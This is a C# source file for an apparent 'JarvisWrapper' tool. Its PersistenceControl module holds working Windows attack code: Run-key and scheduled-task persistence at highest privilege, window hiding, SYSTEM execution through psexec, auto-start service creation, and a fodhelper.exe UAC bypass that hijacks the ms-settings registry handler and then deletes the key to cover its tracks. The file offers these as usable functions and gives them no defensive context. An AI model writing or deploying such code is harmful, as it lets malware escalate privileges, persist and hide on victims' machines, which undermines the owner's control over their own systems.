using System;
using System.IO;
using System.Diagnostics;
using System.Text.Json;
using Microsoft.Win32;
using Microsoft.Win32.TaskScheduler;

namespace JarvisWrapper.Modules
{
    public static class PersistenceControl
    {
        public static string AddToStartup(string name, string executablePath)
        {
            try
            {
                using var key = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true);
                key?.SetValue(name, executablePath);
                return $"Added to startup: {name}";
            }
            catch (Exception ex) { return $"Error: {ex.Message}"; }
        }

        public static string RemoveFromStartup(string name)
        {
            try
            {
                using var key = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true);
                key?.DeleteValue(name, false);
                return $"Removed from startup: {name}";
            }
            catch (Exception ex) { return $"Error: {ex.Message}"; }
        }

        public static string CreateScheduledTask(string taskName, string executablePath, string trigger = "ONLOGON")
        {
            try
            {
                using (TaskService ts = new TaskService())
                {
                    TaskDefinition td = ts.NewTask();
                    td.RegistrationInfo.Description = "Jarvis Wrapper Auto Start";
                    
                    if (trigger.ToUpper() == "ONLOGON")
                        td.Triggers.Add(new LogonTrigger());
                    else if (trigger.ToUpper() == "BOOT")
                        td.Triggers.Add(new BootTrigger());
                    else
                        td.Triggers.Add(new DailyTrigger { DaysInterval = 1 });

                    td.Actions.Add(new ExecAction(executablePath));
                    td.Principal.RunLevel = TaskRunLevel.Highest;
                    ts.RootFolder.RegisterTaskDefinition(taskName, td);
                }
                return $"Task created: {taskName}";
            }
            catch (Exception ex) { return $"Error: {ex.Message}"; }
        }

        public static string DeleteScheduledTask(string taskName)
        {
            try
            {
                using (TaskService ts = new TaskService())
                {
                    ts.RootFolder.DeleteTask(taskName);
                }
                return $"Task deleted: {taskName}";
            }
            catch (Exception ex) { return $"Error: {ex.Message}"; }
        }

        public static string HideWindow(long windowHandle)
        {
            try
            {
                Core.NativeAPI.ShowWindow(new IntPtr(windowHandle), Core.NativeAPI.SW_HIDE);
                return $"Window {windowHandle} hidden.";
            }
            catch (Exception ex) { return $"Error: {ex.Message}"; }
        }

        public static string RunAsSystem(string command)
        {
            try
            {
                var psi = new ProcessStartInfo
                {
                    FileName = "psexec.exe",
                    Arguments = $"-s -i {command}",
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true
                };
                using var proc = Process.Start(psi);
                var output = proc?.StandardOutput.ReadToEnd();
                proc?.WaitForExit();
                return output ?? "Command executed as SYSTEM (requires PsExec.exe)";
            }
            catch (Exception ex) { return $"Error: {ex.Message} - Note: PsExec required from Sysinternals"; }
        }

        public static string BypassUAC(string executablePath)
        {
            try
            {
                // Using fodhelper.exe UAC bypass technique
                string regPath = @"Software\Classes\ms-settings\shell\open\command";
                using (var key = Registry.CurrentUser.CreateSubKey(regPath))
                {
                    key?.SetValue("", executablePath);
                    key?.SetValue("DelegateExecute", "");
                }

                var psi = new ProcessStartInfo
                {
                    FileName = @"C:\Windows\System32\fodhelper.exe",
                    UseShellExecute = true
                };
                Process.Start(psi);

                System.Threading.Thread.Sleep(3000);
                Registry.CurrentUser.DeleteSubKeyTree(@"Software\Classes\ms-settings", false);
                
                return "UAC bypass attempted using fodhelper technique";
            }
            catch (Exception ex) { return $"Error: {ex.Message}"; }
        }

        public static string CreateServicePersistence(string serviceName, string executablePath)
        {
            try
            {
                var psi = new ProcessStartInfo
                {
                    FileName = "sc.exe",
                    Arguments = $"create {serviceName} binPath= \"{executablePath}\" start= auto",
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    Verb = "runas"
                };
                using var proc = Process.Start(psi);
                var output = proc?.StandardOutput.ReadToEnd();
                proc?.WaitForExit();
                return output ?? "Service created";
            }
            catch (Exception ex) { return $"Error: {ex.Message}"; }
        }
    }
}
